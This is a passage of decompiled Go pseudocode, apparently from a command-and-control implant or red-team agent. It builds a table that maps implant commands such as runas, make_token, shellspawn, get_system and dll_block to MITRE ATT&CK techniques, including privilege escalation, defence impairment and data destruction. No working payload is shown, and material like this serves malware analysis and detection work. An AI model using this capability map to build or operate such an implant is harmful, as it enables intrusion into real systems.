    v66 = (`interface {}` *)v719;
    *v67 = v719;
    v67[1] = *v65;
  }
  else
  {
    v66 = (`interface {}` *)v719;
  }
  *v65 = v66;
  memset(&v735.Technique, 0, sizeof(v735.Technique));
  v735.Tactic = sDiscoveryTa000;
  v873 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v873)[0].len = 33;
  (*v873)[0].str = (uint8 *)"Password Policy Discovery (T1201)";
  (*v873)[1].len = 31;
  (*v873)[1].str = (uint8 *)"Remote System Discovery (T1018)";
  v735.Technique.array = (string *)v873;
  v735.Technique.len = 2;
  v735.Technique.cap = 2;
  v848 = v735;
  v718 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v68 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v69 = (`interface {}` *)v718;
  (*v718)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v70 = runtime.gcWriteBarrier2();
    *v70 = (void *)v68;
    v70[1] = v69->data;
  }
  v69->data = (void *)v68;
  v71 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "dcenum", 6);
  v71[1] = (`interface {}` *)&unk_1;
  v71[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v73 = runtime.gcWriteBarrier2();
    v72 = (`interface {}` *)v718;
    *v73 = v718;
    v73[1] = *v71;
  }
  else
  {
    v72 = (`interface {}` *)v718;
  }
  *v71 = v72;
  memset(&v734.Technique, 0, sizeof(v734.Technique));
  v734.Tactic = sDiscoveryTa000;
  v874 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v874)[0].len = 46;
  (*v874)[0].str = (uint8 *)"System Network Configuration Discovery (T1016)";
  v734.Technique.array = (string *)v874;
  v734.Technique.len = 1;
  v734.Technique.cap = 1;
  v848 = v734;
  v717 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v74 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v75 = (`interface {}` *)v717;
  (*v717)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v76 = runtime.gcWriteBarrier2();
    *v76 = (void *)v74;
    v76[1] = v75->data;
  }
  v75->data = (void *)v74;
  v77 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "ipstats", 7);
  v77[1] = (`interface {}` *)&unk_1;
  v77[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v79 = runtime.gcWriteBarrier2();
    v78 = (`interface {}` *)v717;
    *v79 = v717;
    v79[1] = *v77;
  }
  else
  {
    v78 = (`interface {}` *)v717;
  }
  *v77 = v78;
  memset(&v733.Technique, 0, sizeof(v733.Technique));
  v733.Tactic = sDefenseEvasion;
  v875 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v875)[0].len = 29;
  (*v875)[0].str = (uint8 *)"Impair Defenses (T1562 - 001)";
  v733.Technique.array = (string *)v875;
  v733.Technique.len = 1;
  v733.Technique.cap = 1;
  v848 = v733;
  v716 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v80 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v81 = (`interface {}` *)v716;
  (*v716)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v82 = runtime.gcWriteBarrier2();
    *v82 = (void *)v80;
    v82[1] = v81->data;
  }
  v81->data = (void *)v80;
  v83 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "dll_block", 9);
  v83[1] = (`interface {}` *)&unk_1;
  v83[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v85 = runtime.gcWriteBarrier2();
    v84 = (`interface {}` *)v716;
    *v85 = v716;
    v85[1] = *v83;
  }
  else
  {
    v84 = (`interface {}` *)v716;
  }
  *v83 = v84;
  memset(&v732.Technique, 0, sizeof(v732.Technique));
  v732.Tactic = sExfiltrationTa;
  v876 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v876)[0].len = 26;
  (*v876)[0].str = (uint8 *)"Scheduled Transfer (T1029)";
  v732.Technique.array = (string *)v876;
  v732.Technique.len = 1;
  v732.Technique.cap = 1;
  v848 = v732;
  v715 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v86 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v87 = (`interface {}` *)v715;
  (*v715)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v88 = runtime.gcWriteBarrier2();
    *v88 = (void *)v86;
    v88[1] = v87->data;
  }
  v87->data = (void *)v86;
  v89 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "sleep", 5);
  v89[1] = (`interface {}` *)&unk_1;
  v89[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v91 = runtime.gcWriteBarrier2();
    v90 = (`interface {}` *)v715;
    *v91 = v715;
    v91[1] = *v89;
  }
  else
  {
    v90 = (`interface {}` *)v715;
  }
  *v89 = v90;
  memset(&v731.Technique, 0, sizeof(v731.Technique));
  v731.Tactic = sDiscoveryTa000;
  v877 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v877)[0].len = 36;
  (*v877)[0].str = (uint8 *)"File and Directory Discovery (T1083)";
  v731.Technique.array = (string *)v877;
  v731.Technique.len = 1;
  v731.Technique.cap = 1;
  v848 = v731;
  memset(&v808.Technique, 0, sizeof(v808.Technique));
  v808.Tactic = sLateralMovemen;
  v878 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v878)[0].len = 29;
  (*v878)[0].str = (uint8 *)"Remote Services (T1021 - 002)";
  v808.Technique.array = (string *)v878;
  v808.Technique.len = 1;
  v808.Technique.cap = 1;
  `p_[2]interface {}` = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v92 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v93 = (`interface {}` *)`p_[2]interface {}`;
  (*`p_[2]interface {}`)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v94 = runtime.gcWriteBarrier2();
    *v94 = (void *)v92;
    v94[1] = v93->data;
  }
  v93->data = (void *)v92;
  v95 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v96 = (`interface {}` *)`p_[2]interface {}`;
  (*`p_[2]interface {}`)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v97 = runtime.gcWriteBarrier2();
    *v97 = (void *)v95;
    v97[1] = v96[1].data;
  }
  v96[1].data = (void *)v95;
  v98 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C041, 2);
  v98[1] = (`interface {}` *)&unk_2;
  v98[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v100 = runtime.gcWriteBarrier2();
    v99 = (`interface {}` *)`p_[2]interface {}`;
    *v100 = `p_[2]interface {}`;
    v100[1] = *v98;
  }
  else
  {
    v99 = (`interface {}` *)`p_[2]interface {}`;
  }
  *v98 = v99;
  memset(&v847.Technique, 0, sizeof(v847.Technique));
  v847.Tactic = sCommandAndCont;
  v879 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v879)[0].len = 29;
  (*v879)[0].str = (uint8 *)"Ingress Tool Transfer (T1105)";
  v847.Technique.array = (string *)v879;
  v847.Technique.len = 1;
  v847.Technique.cap = 1;
  v808 = v847;
  memset(&v846.Technique, 0, sizeof(v846.Technique));
  v846.Tactic = sLateralMovemen;
  v880 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v880)[0].len = 29;
  (*v880)[0].str = (uint8 *)"Lateral Tool Transfer (T1570)";
  v846.Technique.array = (string *)v880;
  v846.Technique.len = 1;
  v846.Technique.cap = 1;
  v848 = v846;
  v713 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v101 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v102 = (`interface {}` *)v713;
  (*v713)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v103 = runtime.gcWriteBarrier2();
    *v103 = (void *)v101;
    v103[1] = v102->data;
  }
  v102->data = (void *)v101;
  v104 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v105 = (`interface {}` *)v713;
  (*v713)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v106 = runtime.gcWriteBarrier2();
    *v106 = (void *)v104;
    v106[1] = v105[1].data;
  }
  v105[1].data = (void *)v104;
  v107 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C043, 2);
  v107[1] = (`interface {}` *)&unk_2;
  v107[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v109 = runtime.gcWriteBarrier2();
    v108 = (`interface {}` *)v713;
    *v109 = v713;
    v109[1] = *v107;
  }
  else
  {
    v108 = (`interface {}` *)v713;
  }
  *v107 = v108;
  memset(&v845.Technique, 0, sizeof(v845.Technique));
  v845.Tactic = sCommandAndCont;
  v881 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v881)[0].len = 29;
  (*v881)[0].str = (uint8 *)"Ingress Tool Transfer (T1105)";
  v845.Technique.array = (string *)v881;
  v845.Technique.len = 1;
  v845.Technique.cap = 1;
  v848 = v845;
  memset(&v844.Technique, 0, sizeof(v844.Technique));
  v844.Tactic = sLateralMovemen;
  v882 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v882)[0].len = 29;
  (*v882)[0].str = (uint8 *)"Lateral Tool Transfer (T1570)";
  v844.Technique.array = (string *)v882;
  v844.Technique.len = 1;
  v844.Technique.cap = 1;
  v808 = v844;
  v712 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v110 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v111 = (`interface {}` *)v712;
  (*v712)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v112 = runtime.gcWriteBarrier2();
    *v112 = (void *)v110;
    v112[1] = v111->data;
  }
  v111->data = (void *)v110;
  v113 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v114 = (`interface {}` *)v712;
  (*v712)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v115 = runtime.gcWriteBarrier2();
    *v115 = (void *)v113;
    v115[1] = v114[1].data;
  }
  v114[1].data = (void *)v113;
  v116 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C045, 2);
  v116[1] = (`interface {}` *)&unk_2;
  v116[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v118 = runtime.gcWriteBarrier2();
    v117 = (`interface {}` *)v712;
    *v118 = v712;
    v118[1] = *v116;
  }
  else
  {
    v117 = (`interface {}` *)v712;
  }
  *v116 = v117;
  memset(&v842.Technique, 0, sizeof(v842.Technique));
  v842.Tactic = sImpactTa0040;
  v883 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v883)[0].len = 24;
  (*v883)[0].str = (uint8 *)"Data Destruction (T1485)";
  v842.Technique.array = (string *)v883;
  v842.Technique.len = 1;
  v842.Technique.cap = 1;
  v808 = v842;
  v711 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v119 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v120 = (`interface {}` *)v711;
  (*v711)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v121 = runtime.gcWriteBarrier2();
    *v121 = (void *)v119;
    v121[1] = v120->data;
  }
  v120->data = (void *)v119;
  v122 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C047, 2);
  v122[1] = (`interface {}` *)&unk_1;
  v122[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v124 = runtime.gcWriteBarrier2();
    v123 = (`interface {}` *)v711;
    *v124 = v711;
    v124[1] = *v122;
  }
  else
  {
    v123 = (`interface {}` *)v711;
  }
  *v122 = v123;
  memset(&v841.Technique, 0, sizeof(v841.Technique));
  v841.Tactic = sCollectionTa00;
  v884 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v884)[0].len = 25;
  (*v884)[0].str = (uint8 *)"Data Staged (T1074 - 001)";
  v841.Technique.array = (string *)v884;
  v841.Technique.len = 1;
  v841.Technique.cap = 1;
  v808 = v841;
  v710 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v125 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v126 = (`interface {}` *)v710;
  (*v710)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v127 = runtime.gcWriteBarrier2();
    *v127 = (void *)v125;
    v127[1] = v126->data;
  }
  v126->data = (void *)v125;
  v128 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "mkdir", 5);
  v128[1] = (`interface {}` *)&unk_1;
  v128[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v130 = runtime.gcWriteBarrier2();
    v129 = (`interface {}` *)v710;
    *v130 = v710;
    v130[1] = *v128;
  }
  else
  {
    v129 = (`interface {}` *)v710;
  }
  *v128 = v129;
  memset(&v840.Technique, 0, sizeof(v840.Technique));
  v840.Tactic = sImpactTa0040;
  v885 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v885)[0].len = 24;
  (*v885)[0].str = (uint8 *)"Data Destruction (T1485)";
  v840.Technique.array = (string *)v885;
  v840.Technique.len = 1;
  v840.Technique.cap = 1;
  v808 = v840;
  v709 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v131 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v132 = (`interface {}` *)v709;
  (*v709)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v133 = runtime.gcWriteBarrier2();
    *v133 = (void *)v131;
    v133[1] = v132->data;
  }
  v132->data = (void *)v131;
  v134 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "rmdir", 5);
  v134[1] = (`interface {}` *)&unk_1;
  v134[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v136 = runtime.gcWriteBarrier2();
    v135 = (`interface {}` *)v709;
    *v136 = v709;
    v136[1] = *v134;
  }
  else
  {
    v135 = (`interface {}` *)v709;
  }
  *v134 = v135;
  memset(&v839.Technique, 0, sizeof(v839.Technique));
  v839.Tactic = sDiscoveryTa000;
  v886 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v886)[0].len = 31;
  (*v886)[0].str = (uint8 *)"Network Share Discovery (T1135)";
  (*v886)[1].len = 36;
  (*v886)[1].str = (uint8 *)"File and Directory Discovery (T1083)";
  v839.Technique.array = (string *)v886;
  v839.Technique.len = 2;
  v839.Technique.cap = 2;
  v808 = v839;
  v708 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v137 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v138 = (`interface {}` *)v708;
  (*v708)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v139 = runtime.gcWriteBarrier2();
    *v139 = (void *)v137;
    v139[1] = v138->data;
  }
  v138->data = (void *)v137;
  v140 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C049, 2);
  v140[1] = (`interface {}` *)&unk_1;
  v140[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v142 = runtime.gcWriteBarrier2();
    v141 = (`interface {}` *)v708;
    *v142 = v708;
    v142[1] = *v140;
  }
  else
  {
    v141 = (`interface {}` *)v708;
  }
  *v140 = v141;
  memset(&v838.Technique, 0, sizeof(v838.Technique));
  v838.Tactic = sDiscoveryTa000;
  v887 = (`[3]string` *)runtime.newobject(&`RTYPE_[3]string`);
  (*v887)[0].len = 35;
  (*v887)[0].str = (uint8 *)"System Owner/User Discovery (T1033)";
  (*v887)[1].len = 46;
  (*v887)[1].str = (uint8 *)"Permission Groups Discovery (T1069 - 001, 002)";
  (*v887)[2].len = 36;
  (*v887)[2].str = (uint8 *)"Account Discovery (T1087 - 001, 002)";
  v838.Technique.array = (string *)v887;
  v838.Technique.len = 3;
  v838.Technique.cap = 3;
  v808 = v838;
  v707 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v143 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v144 = (`interface {}` *)v707;
  (*v707)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v145 = runtime.gcWriteBarrier2();
    *v145 = (void *)v143;
    v145[1] = v144->data;
  }
  v144->data = (void *)v143;
  v146 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C108, 3);
  v146[1] = (`interface {}` *)&unk_1;
  v146[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v148 = runtime.gcWriteBarrier2();
    v147 = (`interface {}` *)v707;
    *v148 = v707;
    v148[1] = *v146;
  }
  else
  {
    v147 = (`interface {}` *)v707;
  }
  *v146 = v147;
  memset(&v837.Technique, 0, sizeof(v837.Technique));
  v837.Tactic = sPrivilegeEscal;
  v888 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v888)[0].len = 33;
  (*v888)[0].str = (uint8 *)"Valid Accounts (T1078 - 002, 003)";
  (*v888)[1].len = 49;
  (*v888)[1].str = (uint8 *)"Access Token Manipulation (T1134 - 001, 002, 003)";
  v837.Technique.array = (string *)v888;
  v837.Technique.len = 2;
  v837.Technique.cap = 2;
  v808 = v837;
  v706 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v149 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v150 = (`interface {}` *)v706;
  (*v706)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v151 = runtime.gcWriteBarrier2();
    *v151 = (void *)v149;
    v151[1] = v150->data;
  }
  v150->data = (void *)v149;
  v152 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "runas", 5);
  v152[1] = (`interface {}` *)&unk_1;
  v152[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v154 = runtime.gcWriteBarrier2();
    v153 = (`interface {}` *)v706;
    *v154 = v706;
    v154[1] = *v152;
  }
  else
  {
    v153 = (`interface {}` *)v706;
  }
  *v152 = v153;
  memset(&v836.Technique, 0, sizeof(v836.Technique));
  v836.Tactic = sPrivilegeEscal;
  v889 = (`[2]string` *)runtime.newobject(&`RTYPE_[2]string`);
  (*v889)[0].len = 33;
  (*v889)[0].str = (uint8 *)"Valid Accounts (T1078 - 002, 003)";
  (*v889)[1].len = 44;
  (*v889)[1].str = (uint8 *)"Access Token Manipulation (T1134 - 001, 003)";
  v836.Technique.array = (string *)v889;
  v836.Technique.len = 2;
  v836.Technique.cap = 2;
  v808 = v836;
  v705 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v155 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v156 = (`interface {}` *)v705;
  (*v705)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v157 = runtime.gcWriteBarrier2();
    *v157 = (void *)v155;
    v157[1] = v156->data;
  }
  v156->data = (void *)v155;
  v158 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "make_token", 10);
  v158[1] = (`interface {}` *)&unk_1;
  v158[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v160 = runtime.gcWriteBarrier2();
    v159 = (`interface {}` *)v705;
    *v160 = v705;
    v160[1] = *v158;
  }
  else
  {
    v159 = (`interface {}` *)v705;
  }
  *v158 = v159;
  memset(&v835.Technique, 0, sizeof(v835.Technique));
  v835.Tactic = sExecutionTa000;
  v890 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v890)[0].len = 52;
  (*v890)[0].str = (uint8 *)"Command and Scripting Interpreter (T1059 - 001, 003)";
  v835.Technique.array = (string *)v890;
  v835.Technique.len = 1;
  v835.Technique.cap = 1;
  v808 = v835;
  v704 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v161 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v162 = (`interface {}` *)v704;
  (*v704)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v163 = runtime.gcWriteBarrier2();
    *v163 = (void *)v161;
    v163[1] = v162->data;
  }
  v162->data = (void *)v161;
  v164 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C1A7, 3);
  v164[1] = (`interface {}` *)&unk_1;
  v164[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v166 = runtime.gcWriteBarrier2();
    v165 = (`interface {}` *)v704;
    *v166 = v704;
    v166[1] = *v164;
  }
  else
  {
    v165 = (`interface {}` *)v704;
  }
  *v164 = v165;
  memset(&v834.Technique, 0, sizeof(v834.Technique));
  v834.Tactic = sDefenseEvasion;
  v891 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v891)[0].len = 29;
  (*v891)[0].str = (uint8 *)"Impair Defenses (T1562 - 001)";
  v834.Technique.array = (string *)v891;
  v834.Technique.len = 1;
  v834.Technique.cap = 1;
  v808 = v834;
  v703 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v167 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v168 = (`interface {}` *)v703;
  (*v703)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v169 = runtime.gcWriteBarrier2();
    *v169 = (void *)v167;
    v169[1] = v168->data;
  }
  v168->data = (void *)v167;
  v170 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "kill", 4);
  v170[1] = (`interface {}` *)&unk_1;
  v170[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v172 = runtime.gcWriteBarrier2();
    v171 = (`interface {}` *)v703;
    *v172 = v703;
    v172[1] = *v170;
  }
  else
  {
    v171 = (`interface {}` *)v703;
  }
  *v170 = v171;
  memset(&v833.Technique, 0, sizeof(v833.Technique));
  v833.Tactic = sExecutionTa000;
  v892 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v892)[0].len = 52;
  (*v892)[0].str = (uint8 *)"Command and Scripting Interpreter (T1059 - 001, 003)";
  v833.Technique.array = (string *)v892;
  v833.Technique.len = 1;
  v833.Technique.cap = 1;
  v808 = v833;
  memset(&v831.Technique, 0, sizeof(v831.Technique));
  v831.Tactic = sPrivilegeEscal;
  v893 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v893)[0].len = 47;
  (*v893)[0].str = (uint8 *)"Abuse Elevation Control Mechanism (T1548 - 002)";
  v831.Technique.array = (string *)v893;
  v831.Technique.len = 1;
  v831.Technique.cap = 1;
  v848 = v831;
  v702 = (`[2]interface {}` *)runtime.newobject(&`RTYPE_[2]interface {}`);
  v173 = runtime.convT(&RTYPE_main.MitreStruct, &v808);
  v174 = (`interface {}` *)v702;
  (*v702)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v175 = runtime.gcWriteBarrier2();
    *v175 = (void *)v173;
    v175[1] = v174->data;
  }
  v174->data = (void *)v173;
  v176 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v177 = (`interface {}` *)v702;
  (*v702)[1].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v178 = runtime.gcWriteBarrier2();
    *v178 = (void *)v176;
    v178[1] = v177[1].data;
  }
  v177[1].data = (void *)v176;
  v179 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "shellspawn", 10);
  v179[1] = (`interface {}` *)&unk_2;
  v179[2] = (`interface {}` *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v181 = runtime.gcWriteBarrier2();
    v180 = (`interface {}` *)v702;
    *v181 = v702;
    v181[1] = *v179;
  }
  else
  {
    v180 = (`interface {}` *)v702;
  }
  *v179 = v180;
  memset(&v830.Technique, 0, sizeof(v830.Technique));
  v830.Tactic = sDiscoveryTa000;
  v894 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v894)[0].len = 25;
  (*v894)[0].str = (uint8 *)"Process Discovery (T1057)";
  v830.Technique.array = (string *)v894;
  v830.Technique.len = 1;
  v830.Technique.cap = 1;
  v848 = v830;
  v701 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v182 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v183 = (`interface {}` *)v701;
  (*v701)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v184 = runtime.gcWriteBarrier2();
    *v184 = (void *)v182;
    v184[1] = v183->data;
  }
  v183->data = (void *)v182;
  v185 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, &unk_84C001, 2);
  v185[1] = (`interface {}` *)&unk_1;
  v185[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v187 = runtime.gcWriteBarrier2();
    v186 = (`interface {}` *)v701;
    *v187 = v701;
    v187[1] = *v185;
  }
  else
  {
    v186 = (`interface {}` *)v701;
  }
  *v185 = v186;
  memset(&v829.Technique, 0, sizeof(v829.Technique));
  v829.Tactic = sDefenseEvasion;
  v895 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v895)[0].len = 39;
  (*v895)[0].str = (uint8 *)"Access Token Manipulation (T1134 - 004)";
  v829.Technique.array = (string *)v895;
  v829.Technique.len = 1;
  v829.Technique.cap = 1;
  v848 = v829;
  v700 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v188 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v189 = (`interface {}` *)v700;
  (*v700)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v190 = runtime.gcWriteBarrier2();
    *v190 = (void *)v188;
    v190[1] = v189->data;
  }
  v189->data = (void *)v188;
  v191 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "set_parent", 10);
  v191[1] = (`interface {}` *)&unk_1;
  v191[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v193 = runtime.gcWriteBarrier2();
    v192 = (`interface {}` *)v700;
    *v193 = v700;
    v193[1] = *v191;
  }
  else
  {
    v192 = (`interface {}` *)v700;
  }
  *v191 = v192;
  memset(&v828.Technique, 0, sizeof(v828.Technique));
  v828.Tactic = sCommandAndCont;
  v896 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v896)[0].len = 25;
  (*v896)[0].str = (uint8 *)"Fallback Channels (T1008)";
  v828.Technique.array = (string *)v896;
  v828.Technique.len = 1;
  v828.Technique.cap = 1;
  v848 = v828;
  v699 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v194 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v195 = (`interface {}` *)v699;
  (*v699)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v196 = runtime.gcWriteBarrier2();
    *v196 = (void *)v194;
    v196[1] = v195->data;
  }
  v195->data = (void *)v194;
  v197 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "switch_profile", 14);
  v197[1] = (`interface {}` *)&unk_1;
  v197[2] = (`interface {}` *)&unk_1;
  if ( dword_B89DB0 != 0 )
  {
    v199 = runtime.gcWriteBarrier2();
    v198 = (`interface {}` *)v699;
    *v199 = v699;
    v199[1] = *v197;
  }
  else
  {
    v198 = (`interface {}` *)v699;
  }
  *v197 = v198;
  memset(&v827.Technique, 0, sizeof(v827.Technique));
  v827.Tactic = sPrivilegeEscal;
  v897 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
  (*v897)[0].len = 44;
  (*v897)[0].str = (uint8 *)"Access Token Manipulation (T1134 - 001, 003)";
  v827.Technique.array = (string *)v897;
  v827.Technique.len = 1;
  v827.Technique.cap = 1;
  v848 = v827;
  v698 = (`[1]interface {}` *)runtime.newobject(&`RTYPE_[1]interface {}`);
  v200 = runtime.convT(&RTYPE_main.MitreStruct, &v848);
  v201 = (`interface {}` *)v698;
  (*v698)[0].type = &RTYPE_main.MitreStruct;
  if ( dword_B89DB0 != 0 )
  {
    v202 = runtime.gcWriteBarrier2();
    *v202 = (void *)v200;
    v202[1] = v201->data;
  }
  v201->data = (void *)v200;
  v203 = (`interface {}` **)runtime.mapassign_faststr(&`RTYPE_map[string][]interface {}`, v730, "get_system", 10);
